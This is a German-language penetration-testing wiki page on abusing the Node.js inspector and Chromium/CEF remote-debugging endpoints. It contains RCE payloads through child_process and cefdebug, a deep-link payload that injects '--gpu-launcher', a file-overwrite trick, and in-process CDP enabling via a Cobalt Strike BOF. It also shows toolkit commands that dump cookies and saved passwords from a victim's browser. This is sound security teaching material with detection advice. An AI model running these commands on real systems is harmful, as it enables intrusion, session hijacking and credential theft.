# <span class="translation-source-anchor" id="node-inspectorcef-debug-abuse"></span>Missbrauch des Node-Inspektors/CEF-Debuggers

{{#include ../../banners/hacktricks-training.md}}

Zu den historischen Praxisbeispielen zählen der Multimaster-Leitfaden und der Debugger-Angriff CVE-2019-1414 auf Visual Studio Code. Nutze sie als versionsspezifischen Kontext, statt davon auszugehen, dass jedes aktuelle Electron- oder Chromium-Ziel dieselben Funktionen bereitstellt.<sup>[[1]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="basic-information"></span>Grundlegende Informationen

[Aus der Dokumentation](https://nodejs.org/learn/getting-started/debugging): Wird der Prozess mit dem Schalter `--inspect` gestartet, wartet ein Node.js-Prozess auf eine Debugging-Verbindung. Standardmäßig (**default**) wartet er unter Host und Port **`127.0.0.1:9229`**. Jedem Prozess wird außerdem eine **eindeutige** **UUID** zugewiesen.<sup>[[4]](#references)</sup>

Um eine Verbindung herzustellen, müssen Inspector-Clients Hostadresse, Port und UUID kennen und angeben. Eine vollständige URL sieht etwa so aus: `ws://127.0.0.1:9229/0f2c936f-b1cd-4ac9-aab3-f63b0f33d55e`.<sup>[[4]](#references)</sup>

> [!WARNING]
> Da der **Debugger uneingeschränkten Zugriff auf die Node.js-Ausführungsumgebung hat**, kann ein böswilliger Akteur, der eine Verbindung zu diesem Port herstellen kann, möglicherweise beliebigen Code im Namen des Node.js-Prozesses ausführen (**potenzielle Rechteausweitung**).<sup>[[4]](#references)</sup>

Es gibt mehrere Möglichkeiten, einen Inspector zu starten:<sup>[[4]](#references)</sup>

```bash
node --inspect app.js #Will run the inspector in port 9229
node --inspect=4444 app.js #Will run the inspector in port 4444
node --inspect=0.0.0.0:4444 app.js #Will run the inspector all ifaces and port 4444
node --inspect-brk=0.0.0.0:4444 app.js #Will run the inspector all ifaces and port 4444
# --inspect-brk also pauses at the start of the user script

node --inspect --inspect-port=0 app.js #Will run the inspector in a random port
# Note that using "--inspect-port" without "--inspect" or "--inspect-brk" won't run the inspector
```

Wenn du einen überwachten Prozess startest, wird etwa Folgendes angezeigt:<sup>[[4]](#references)</sup>

```
Debugger ending on ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
For help, see: https://nodejs.org/en/docs/inspector
```

Auf **CEF** (**Chromium Embedded Framework**) basierende Prozesse können mit `--remote-debugging-port=9222` einen Debugger bereitstellen. Dadurch wird der Browser über das [**Chrome DevTools Protocol**](https://chromedevtools.github.io/devtools-protocol/) zugänglich gemacht und nicht über einen Node.js-Inspector. Payloads, die auf dem Node.js-Objekt `process` basieren, sind daher standardmäßig nicht direkt anwendbar.<sup>[[2]](#references)[[5]](#references)</sup>

Wenn du einen Browser mit aktiviertem Debugging startest, wird etwa Folgendes angezeigt:<sup>[[2]](#references)[[5]](#references)</sup>

```
DevTools listening on ws://127.0.0.1:9222/devtools/browser/7d7aa9d9-7c61-4114-b4c6-fcf5c35b4369
```

### <span class="translation-source-anchor" id="enumerating-and-driving-a-cdp-endpoint"></span>Einen CDP-Endpunkt ermitteln und steuern

Die HTTP-Ermittlungsendpunkte unterscheiden zwischen dem WebSocket des **Browsers** und den WebSockets einzelner **Ziele** (Tab, Worker, Erweiterung usw.). Rufe für den Browser-Endpunkt `/json/version` und für Ziele `/json/list` ab. Die zurückgegebenen Werte von `webSocketDebuggerUrl` lassen sich anschließend direkt mit den JSON-RPC-ähnlichen Nachrichten des CDP steuern.<sup>[[5]](#references)</sup>

```bash
# Browser metadata and browser-level WebSocket
curl -s http://127.0.0.1:9222/json/version | jq

# Pages/workers and their target-level WebSockets
curl -s http://127.0.0.1:9222/json/list |
  jq '.[] | {id, type, title, url, webSocketDebuggerUrl}'

BROWSER_WS=$(curl -s http://127.0.0.1:9222/json/version | jq -r .webSocketDebuggerUrl)
PAGE_WS=$(curl -s http://127.0.0.1:9222/json/list | jq -r '[.[] | select(.type=="page")][0].webSocketDebuggerUrl')
```

Stelle beispielsweise mit `websocat "$BROWSER_WS"` eine Verbindung her und sende `{"id":1,"method":"Target.getTargets"}` oder `{"id":2,"method":"Storage.getCookies"}`. Bei einem Seitenziel (`websocat "$PAGE_WS"`) wird `Runtime.evaluate` im betreffenden Renderer ausgeführt, und `Page.captureScreenshot` liefert einen Base64-kodierten Screenshot. `document.cookie` kann keine `HttpOnly`-Cookies offenlegen, während `Storage.getCookies` den Browser nach seinem Cookie-Speicher fragt.<sup>[[5]](#references)</sup>

```json
{"id":3,"method":"Runtime.evaluate","params":{"expression":"({url:location.href,title:document.title,cookie:document.cookie})","returnByValue":true}}
{"id":4,"method":"Page.captureScreenshot","params":{"format":"png"}}
```

### Browser, WebSockets und Same-Origin-Policy <a href="#browsers-websockets-and-same-origin-policy" id="browsers-websockets-and-same-origin-policy"></a>

Websites, die in einem Webbrowser geöffnet sind, können im Rahmen des Browser-Sicherheitsmodells WebSocket- und HTTP-Anfragen stellen. Eine **initiale HTTP-Verbindung** ist erforderlich, um eine **eindeutige Debugger-Sitzungs-ID abzurufen**. Die **Same-Origin-Policy** **verhindert** , dass Websites **diese HTTP-Verbindung** herstellen können. Für zusätzliche Sicherheit vor [**DNS-Rebinding-Angriffen**](https://en.wikipedia.org/wiki/DNS_rebinding) prüft Node.js, ob die **„Host“-Header** für die Verbindung entweder eine **IP-Adresse** oder exakt **`localhost`** angeben.<sup>[[4]](#references)</sup>

> [!TIP]
> Diese **Sicherheitsmaßnahme verhindert, dass der Inspector zum Ausführen von Code missbraucht wird** , indem **einfach eine HTTP-Anfrage gesendet wird** (was durch Ausnutzen einer SSRF-Schwachstelle möglich wäre).<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="starting-inspector-in-running-processes"></span>Inspector in laufenden Prozessen starten

Du kannst das **Signal SIGUSR1** an einen laufenden Node.js-Prozess senden, damit dieser den **Inspector** auf dem Standardport startet. Beachte jedoch, dass du über ausreichende Berechtigungen verfügen musst. Dadurch erhältst du möglicherweise **privilegierten Zugriff auf Informationen innerhalb des Prozesses** , aber keine direkte Rechteausweitung.<sup>[[4]](#references)</sup>

```bash
kill -s SIGUSR1 <nodejs-ps>
# After an URL to access the debugger will appear. e.g. ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
```

> [!TIP]
> Das ist in Containern nützlich, denn **den Prozess herunterzufahren und einen neuen zu starten** , mit `--inspect`, ist **keine Option** , da der **Container** zusammen mit dem Prozess **beendet** wird.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="connect-to-inspectordebugger"></span>Mit dem Inspector/Debugger verbinden

Um eine Verbindung zu einem **Chromium-basierten Browser** herzustellen, kannst du in Chrome bzw. Edge die URLs `chrome://inspect` bzw. `edge://inspect` aufrufen. Klicke auf die Schaltfläche „Konfigurieren“ und vergewissere dich, dass der **Zielhost und -port** korrekt aufgeführt sind. Das Bild zeigt ein Beispiel für Remote Code Execution (RCE):<sup>[[2]](#references)[[4]](#references)</sup>

![Danach wird eine URL für den Zugriff auf den Debugger angezeigt, z. B. ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d – Mit dem Inspector/Debugger verbinden: Um eine Verbindung zu einem Chromium-basierten Browser herzustellen, ...](<../../images/image (674).png>)

Über die **Kommandozeile** kannst du mit folgendem Befehl eine Verbindung zu einem Debugger/Inspector herstellen:<sup>[[2]](#references)[[4]](#references)</sup>

```bash
node inspect <ip>:<port>
node inspect 127.0.0.1:9229
# RCE example from debug console
debug> exec("process.mainModule.require('child_process').exec('/Applications/iTerm.app/Contents/MacOS/iTerm2')")
```

Mit dem Tool [**https://github.com/taviso/cefdebug**](https://github.com/taviso/cefdebug) kannst du lokal laufende **Inspectoren finden** und Code in sie **einschleusen**.<sup>[[2]](#references)</sup>

```bash
#List possible vulnerable sockets
./cefdebug.exe
#Check if possibly vulnerable
./cefdebug.exe --url ws://127.0.0.1:3585/5a9e3209-3983-41fa-b0ab-e739afc8628a --code "process.version"
#Exploit it
./cefdebug.exe --url ws://127.0.0.1:3585/5a9e3209-3983-41fa-b0ab-e739afc8628a --code "process.mainModule.require('child_process').exec('calc')"
```

> [!TIP]
> Beachte, dass **Node.js-RCE-Exploits nicht funktionieren** , wenn eine Verbindung zu einem Browser über das [**Chrome DevTools Protocol**](https://chromedevtools.github.io/devtools-protocol/) besteht (du musst die API daraufhin untersuchen, was sich damit Interessantes anstellen lässt damit anstellen kann).<sup>[[2]](#references)[[5]](#references)</sup>

## <span class="translation-source-anchor" id="rce-in-nodejs-debuggerinspector"></span>RCE im Node.js-Debugger/Inspector

> [!TIP]
> Wenn du hierher gekommen bist, um herauszufinden, wie du [**über einen XSS-Angriff in Electron RCE erhältst, sieh dir bitte diese Seite an.**](../../desktop-application-security/electron-desktop-apps/index.html)

Einige gängige Möglichkeiten, **RCE** zu erreichen, wenn du dich mit einem Node-**Inspector** **verbinden** kannst, sind etwa folgende (es sieht so aus, als würde das **bei einer Verbindung über das Chrome DevTools Protocol nicht funktionieren**):<sup>[[2]](#references)</sup>

```javascript
process.mainModule.require("child_process").exec("calc")
window.appshell.app.openURLInDefaultBrowser("c:/windows/system32/calc.exe")
require("child_process").spawnSync("calc.exe")
Browser.open(JSON.stringify({ url: "c:\\windows\\system32\\calc.exe" }))
```

## <span class="translation-source-anchor" id="chrome-devtools-protocol-payloads"></span>Payloads für das Chrome DevTools Protocol

Die API findest du hier: [https://chromedevtools.github.io/devtools-protocol/](https://chromedevtools.github.io/devtools-protocol/).<sup>[[5]](#references)</sup>
In diesem Abschnitt liste ich einfach interessante Dinge auf, von denen ich weiß, dass sie zum Ausnutzen dieses Protokolls verwendet wurden.

### <span class="translation-source-anchor" id="chrome-136-default-profile-restriction"></span>Chrome 136+: Einschränkung für das Standardprofil

Ab **Chrome 136** ignoriert Chrome `--remote-debugging-port` und `--remote-debugging-pipe`, wenn sie auf das **standardmäßige Chrome-Datenverzeichnis** verweisen. Der Schalter muss mit einem nicht standardmäßigen `--user-data-dir` kombiniert werden. Dessen separater Verschlüsselungsschlüssel und isolierter Browserzustand verhindern, dass die einfache Flag-basierte Methode das normale authentifizierte Profil des Nutzers offenlegt. Es sollte nicht ohne Überprüfung angenommen werden, dass diese Chrome-spezifische Einschränkung auch für ältere Chrome-Versionen, Chrome for Testing, Electron-/CEF-Anwendungen oder andere Chromium-Derivate gilt.<sup>[[14]](#references)</sup>

```bash
# Valid current-Chrome debugging setup, but this is a new isolated profile
google-chrome --remote-debugging-port=9222 --user-data-dir=/tmp/chrome-cdp-lab
```

Daher beweist ein laufender Chrome-Prozess, der nur mit `--remote-debugging-port` gestartet wurde, **nicht** , dass CDP aktiviert wurde. Prüfen Sie den Listener und `/json/version` und ermitteln Sie, welches Profil tatsächlich dahintersteht.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="parameter-injection-via-deep-links"></span>Parameterinjektion über Deep Links

Bei [**CVE-2021-38112**](https://rhinosecuritylabs.com/aws/cve-2021-38112-aws-workspaces-rce/) entdeckte Rhino Security, dass eine auf CEF basierende Anwendung im System eine benutzerdefinierte **UR**I registrierte (workspaces://index.html) die die vollständige URI entgegennahm und anschließend die **auf CEF basierende Anwendu**ng mit einer Konfiguration startete, die teilweise aus dieser URI zusammengesetzt wurde.<sup>[[8]](#references)</sup>

Es wurde entdeckt, dass die URI-Parameter URL-dekodiert und zum Starten der CEF-basierten Anwendung verwendet wurden, wodurch ein Benutzer das Flag **injizieren** konnte: **`--gpu-launcher`** in die **Befehlszeile** einfügen und beliebige Befehle ausführen.<sup>[[8]](#references)</sup>

Ein Payload wie dieser:

```
workspaces://anything%20--gpu-launcher=%22calc.exe%22@REGISTRATION_CODE
```

führt calc.exe aus.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="overwrite-files"></span>Dateien überschreiben

Ändern Sie den Ordner, in dem **heruntergeladene Dateien gespeichert werden** , und laden Sie eine Datei herunter, um häufig verwendeten **Quellcode** der Anwendung mit Ihrem **Schadcode** zu **überschreiben** .<sup>[[5]](#references)[[6]](#references)</sup>

```javascript
ws = new WebSocket(url) //URL of the chrome devtools service
ws.send(
  JSON.stringify({
    id: 42069,
    method: "Browser.setDownloadBehavior",
    params: {
      behavior: "allow",
      downloadPath: "/code/",
    },
  })
)
```

### <span class="translation-source-anchor" id="webdriver-rce-and-exfiltration"></span>RCE und Datenexfiltration über WebDriver

STAR Labs zeigte, dass offengelegte WebDriver-/CDP-Dienste beliebige Datei-Lesezugriffe und RCE ermöglichen können; DNS-Rebinding kann die Exploit-Kette in bestimmten Konfigurationen vervollständigen.<sup>[[9]](#references)</sup>

Der WebDriver-Dienst von ChromeDriver ist von Chrome DevTools/CDP getrennt. Seine Fähigkeit [`goog:chromeOptions.binary`](https://developer.chrome.com/docs/chromedriver/capabilities) legt die ausführbare Browserdatei fest, die für eine neue Sitzung gestartet wird. Kann ein nicht privilegierter Aufrufer einen als Root ausgeführten ChromeDriver-Dienst erreichen und eine Sitzung mit einem vom Aufrufer kontrollierten Pfad zur ausführbaren Datei anfordern, kann dieser Start die Privilegiengrenze des Dienstes überschreiten. Eine leere Antwort auf `/sessions` klärt nicht, ob neue Sitzungen erstellt werden können. Prüfen Sie Prozessbesitzer, tatsächliche Erreichbarkeit des Listeners, Sitzungsautorisierung, Zugriff auf ausführbare Dateien und Einschränkungen, bevor Sie zu dem Schluss kommen, dass dieser Angriffsweg nutzbar ist; ein Prozessname oder ein üblicher Port allein reicht nicht aus. [Googles Sicherheitshinweise](https://developer.chrome.com/docs/chromedriver/security-considerations) empfehlen, ChromeDriver unter einem nicht privilegierten Konto auszuführen. Bei der passiven Erkundung sollte keine WebDriver-Sitzung erstellt werden.

Weitere historische Fälle zu Browserautomatisierung und Chromium-Sicherheit finden Sie im Counter-WebDriver-Bericht sowie in den Project-Zero-Sicherheitslücken 773, 1742 und 1944.<sup>[[10]](#references)[[11]](#references)[[12]](#references)[[13]](#references)</sup>

### <span class="translation-source-anchor" id="enabling-cdp-inside-a-live-chromium-process"></span>CDP in einem laufenden Chromium-Prozess aktivieren

Die Beschränkung für das Standardprofil von Chrome blockiert nur die Aktivierung über die Befehlszeile. Mit ausreichendem Zugriff als derselbe Benutzer, um den Browserprozess zu manipulieren, rufen der ursprüngliche [**CDP-Enabler**](https://github.com/deathflamingo/CDP-Enabler) und der Cobalt-Strike-[**CDP-Enable-BOF**](https://github.com/kingofthenops/CDP-Enable-BOF) Chromiums nicht exportierte Funktion `content::DevToolsAgentHost::StartRemoteDebuggingServer` im bereits laufenden Prozess `chrome.exe` oder `msedge.exe` auf. Der Endpunkt gehört somit zum echten Profil und behält dessen Tabs, Erweiterungen, Cookies und authentifizierten Status bei.<sup>[[15]](#references)[[16]](#references)[[18]](#references)</sup>

Bei gewöhnlichen x64-Chrome-/Edge-Prozessen findet der BOF das Browserfenster und die geladene `chrome.dll`/`msedge.dll`, durchsucht das entfernte PE nach maskierten Signaturen, reserviert Speicher für Stubs und einen Kontextblock, ersetzt vorübergehend die Fensterprozedur, und löst den abschließenden Aufruf im Browser auf dem **UI-Thread** aus. Zu den relevanten Laufzeitparametern gehören `StartRemoteDebuggingServer`, Chromiums `operator new`, `TCPServerSocketFactory::CreateForHttpServer` und die Vtable der Factory. Die Ausführung wird abgebrochen, sofern eine erforderliche Signatur nicht genau einmal gefunden wird.<sup>[[15]](#references)[[16]](#references)</sup>

Der BOF akzeptiert einen Browsermodus und einen optionalen Port. Anschließend kann das Hilfsskript den Endpunkt überprüfen und Cookies erfassen; `chrome-iso` ist ein separater Pfad für die Windows-Prozessisolationsgrenze von Chrome.<sup>[[16]](#references)</sup>

```text
cdp-enable chrome
cdp-enable edge 9301
cdp-enable chrome-iso
python .\grab_cookies.py --port 9222 --output cookies.json
```

Der Pfad `chrome-iso` verwendet für den isolierten Prozess ausschließlich Handles mit eingeschränkten Abfragerrechten. Er identifiziert die installierte `chrome.dll`, deren PE-Imagegröße der des laufenden Prozesses entspricht, löst Symbole aus diesem lokalen Image auf, und verwendet Chromiums `WindowImpl`-Dispatch sowie synchrones `WM_COPYDATA` und einen User32-Hook aus einem vorhandenen Image, um den UI-Thread zu erreichen.<sup>[[16]](#references)</sup>

> [!WARNING]
> Dies ist eine **Manipulation eines Browserprozesses nach einer Kompromittierung** und kein Umgehen der Authentifizierung über das Netzwerk. Die Technik ist buildabhängig, da die relevanten C++-Symbole nicht exportiert werden und sich nach Browser-Updates ändern können.<sup>[[15]](#references)[[16]](#references)[[18]](#references)</sup>

#### <span class="translation-source-anchor" id="refreshing-signatures-after-browser-updates"></span>Signaturen nach Browser-Updates aktualisieren

Verwenden Sie genau die auf dem Ziel installierte Version von `chrome.dll` oder `msedge.dll` sowie die dazugehörige PDB. `symchk.exe` aus dem Windows SDK lädt die Symbole herunter; die Skripte im Repository suchen anschließend `StartRemoteDebuggingServer`, ermitteln die Parameter für den Allocator und die Socket-Factory oder überprüfen jede im BOF eingebettete Signatur.<sup>[[16]](#references)[[18]](#references)</sup>

```powershell
# Run from a directory containing the exact target DLL
& 'C:\Program Files (x86)\Windows Kits\10\Debuggers\x64\symchk.exe' /v chrome.dll /s 'srv*C:\symbols*https://chromium-browser-symsrv.commondatastorage.googleapis.com'
symchk /v /ocx edge-symchk.txt /s 'SRV*C:\symbols*https://msdl.microsoft.com/download/symbols' .\msedge.dll

python .\find_start_server.py .\chrome.dll 'C:\symbols\...\chrome.dll.pdb'
python .\find_cdp_inputs.py .\chrome.dll 'C:\symbols\...\chrome.dll.pdb'
python .\find_cdp_inputs.py .\chrome.dll --validate-bof-signatures
```

Ein Ergebnis mit null oder mehreren Treffern darf nicht durch eine willkürliche Adresse ersetzt werden. Wenn sich ein bekanntes Muster für `operator new` oder `CreateForHttpServer` zu stark geändert hat, um eine neue Maske abzuleiten, verwenden Sie `pe_signature_finder.py` mit der PDB, um das Symbol zu untersuchen und eine Bytefolge abzuleiten, die im Zielmodul eindeutig ist.<sup>[[16]](#references)[[18]](#references)</sup>

#### <span class="translation-source-anchor" id="authenticated-browser-extraction-with-cdp-toolkit"></span>Extraktion aus authentifizierten Browsern mit CDP Toolkit

Diese Technik entschlüsselt App-Bound Encryption (ABE) nicht offline und hebt auch keine Gerätebindung auf. Stattdessen dient der legitime Browser als **Entschlüsselungsorakel und Proxy für authentifizierte Interaktionen**: `Storage.getCookies` fragt den laufenden Browser nach seinem Cookie-Speicher, während Navigations- und Screencast-Workflows Anfragen, Speicher, Unternehmensauthentifizierung und gerätegebundenes Verhalten im vorhandenen Browser des Opfers belassen.<sup>[[17]](#references)[[18]](#references)</sup>

Nachdem der Loopback-CDP-Listener über den Pivot des Operators geleitet wurde, kann [**CDP Toolkit**](https://github.com/kingofthenops/CDP-toolkit) gängige Artefakte auflisten und erfassen.<sup>[[17]](#references)[[18]](#references)</sup>

```powershell
pip install -e .
cdptk discover --cdp-endpoint http://127.0.0.1:9222
cdptk tabs list --cdp-endpoint http://127.0.0.1:9222
cdptk cookies dump --cdp-endpoint http://127.0.0.1:9222 --out cookies.json
cdptk tabs screenshot 1 --cdp-endpoint http://127.0.0.1:9222 --out tab.png
cdptk history search azure --cdp-endpoint http://127.0.0.1:9222 --limit 50
cdptk bookmarks list --cdp-endpoint http://127.0.0.1:9222 --out bookmarks.json
cdptk saved-passwords list --cdp-endpoint http://127.0.0.1:9222
cdptk extensions list --cdp-endpoint http://127.0.0.1:9222
```

`discover`, `tabs list`, `cookies dump` und `tabs screenshot` sind größtenteils Wrapper für `/json/version`, die Zielliste, `Storage.getCookies` und `Page.captureScreenshot`. Für Verlauf, Lesezeichen, Erweiterungen und Passwortmetadaten ist dagegen ein temporäres WebUI-Ziel unter `chrome://`/`edge://` erforderlich: Das Toolkit wartet, bis die Oberfläche gerendert wurde, untersucht ihr Modell oder DOM, erfasst das Ergebnis und schließt das Ziel.<sup>[[17]](#references)[[18]](#references)</sup>

`saved-passwords dump` geht noch weiter: Es öffnet den tatsächlichen Ursprung der gespeicherten Anmeldedaten, fokussiert ein Anmeldefeld, wählt mithilfe von CDP-Eingabeereignissen den nativen AutoFill-Vorschlag aus und liest die ausgefüllten Werte aus. Ursprung/Port/Pfad müssen genau mit dem Bereich des gespeicherten Passworts übereinstimmen; der sichtbare Modus ist die zuverlässige Standardeinstellung, da das Vorschlags-Popup zur nativen Browseroberfläche gehört.<sup>[[17]](#references)[[18]](#references)</sup>

Für Live-Interaktionen überträgt `browser-takeover screencast` Einzelbilder und sendet Eingaben an ein echtes Ziel (einschließlich Hintergrund- oder Off-Screen-Modi). `browser-takeover proxy` nimmt stattdessen lokal HTTP- und HTTPS-`CONNECT`-Verbindungen entgegen und führt Upstream-Anfragen über verborgene Chrome-Ziele aus, wobei auf Hintergrund-Tabs zurückgegriffen wird, wenn verborgene Ziele nicht verfügbar sind; dadurch bleibt der Netzwerk-/Authentifizierungskontext des Opfers erhalten, doch bei komplexen clientseitigen Anwendungen ist die Wiedergabetreue geringer, da der Browser des Operators die zurückgegebenen Inhalte rendert.<sup>[[17]](#references)[[18]](#references)</sup>

Zur Erkennung sollten Sie sich nicht allein auf die Befehlszeilentelemetrie von `--remote-debugging-*` verlassen: Korrelieren Sie auch ungewöhnliche Handles und Speicheroperationen gegen Browserprozesse (`PROCESS_VM_OPERATION`, `PROCESS_VM_WRITE`, Thread-Erstellung), DLL-Injektionen und unerwartete Loopback-Listening-Sockets, die Chrome/Edge gehören.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="post-exploitation"></span>Nach der Ausnutzung

In einer realen Umgebung wurde **nach der Kompromittierung** eines Benutzer-PCs mit Chromium-basiertem Browser früher häufig der Browser mit aktivierter Debugging-Funktion neu gestartet und der Loopback-Port weitergeleitet. Dies kann den Browserverlauf des Opfers auf Produkten/Builds offenlegen, die das ausgewählte Profil noch akzeptieren. Chrome 136 und höher berücksichtigt dies jedoch nicht für sein Standarddatenverzeichnis.<sup>[[7]](#references)[[14]](#references)</sup>

Der ursprüngliche Neustartbefehl ist unten für ältere bzw. versionsspezifische Ziele aufgeführt. Der zweite Befehl ist die unterstützte Variante für das aktuelle Chrome, erstellt jedoch ein isoliertes Profil, anstatt den normalen authentifizierten Zustand des Opfers wiederherzustellen.<sup>[[7]](#references)[[14]](#references)</sup>

```powershell
# Historical: verify whether the target actually honors it
Start-Process "Chrome" "--remote-debugging-port=9222 --restore-last-session"

# Current Chrome: CDP works, but against a new profile
Start-Process "Chrome" "--remote-debugging-port=9222 --user-data-dir=$env:TEMP\chrome-cdp"
```

Informationen zu Chromium-Neustarts, Erweiterungen und CDP-Techniken speziell für macOS finden Sie unter [Chromium-Injektion unter macOS](../../macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-chromium-injection.md).



## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [HackTheBox – Multimaster (IppSec)](https://www.youtube.com/watch?v=iwR746pfTEc&t=6345s)
- [2] [taviso/cefdebug – Tool zur Untersuchung und Ausnutzung des CEF/Chromium-Debuggers](https://github.com/taviso/cefdebug)
- [3] [CVE-2019-1414: Remotecodeausführung in Visual Studio Code über den Chrome-DevTools-Debugger](https://iwantmore.pizza/posts/cve-2019-1414.html)
- [4] [Node.js-Debugging-Leitfaden – Erste Schritte](https://nodejs.org/learn/getting-started/debugging)
- [5] [Chrome-DevTools-Protokoll](https://chromedevtools.github.io/devtools-protocol/)
- [6] [corCTF 2021 Write-up – saasme (Larry Yuan)](https://larry.science/post/corctf-2021/#saasme-2-solves)
- [7] [Post-Exploitation: Missbrauch der Chrome-Debugging-Funktion zur Beobachtung und Fernsteuerung von Browsersitzungen](https://embracethered.com/blog/posts/2020/chrome-spy-remote-control/)
- [8] [CVE-2021-38112: Remotecodeausführung in AWS WorkSpaces](https://rhinosecuritylabs.com/aws/cve-2021-38112-aws-workspaces-rce/)
- [9] [Sprichst du mit mir? – WebDriver-RCE über DNS-Rebinding und CDP (STAR Labs)](https://starlabs.sg/blog/2021/04-you-talking-to-me/)
- [10] [Counter Webdriver – Vom Bot zur RCE](https://medium.com/@knownsec404team/counter-webdriver-from-bot-to-rce-b5bfb309d148)
- [11] [Google Project Zero, Eintrag 773 (Chromium-Bugtracker)](https://bugs.chromium.org/p/project-zero/issues/detail?id=773)
- [12] [Google Project Zero, Eintrag 1742 (Chromium-Bugtracker)](https://bugs.chromium.org/p/project-zero/issues/detail?id=1742)
- [13] [Google Project Zero, Eintrag 1944 (Chromium-Bugtracker)](https://bugs.chromium.org/p/project-zero/issues/detail?id=1944)
- [14] [Änderungen an den Remote-Debugging-Schaltern zur Verbesserung der Sicherheit – Chrome für Entwickler](https://developer.chrome.com/blog/remote-debugging-port)
- [15] [CDP in einen laufenden Edge-Browser einschleusen: Ein tiefer Einblick in die Instrumentierung der Browser-Laufzeit](https://deathflamingo.com/blog/cdp_enabler/)
- [16] [kingofthenops/CDP-Enable-BOF](https://github.com/kingofthenops/CDP-Enable-BOF)
- [17] [kingofthenops/CDP-toolkit](https://github.com/kingofthenops/CDP-toolkit)
- [18] [SpecterOps – Rückkehr des Cookie-Monsters](https://specterops.io/blog/2026/08/13/chrome-devtools-protocol-cookie-theft/)
{{#include ../../banners/hacktricks-training.md}}
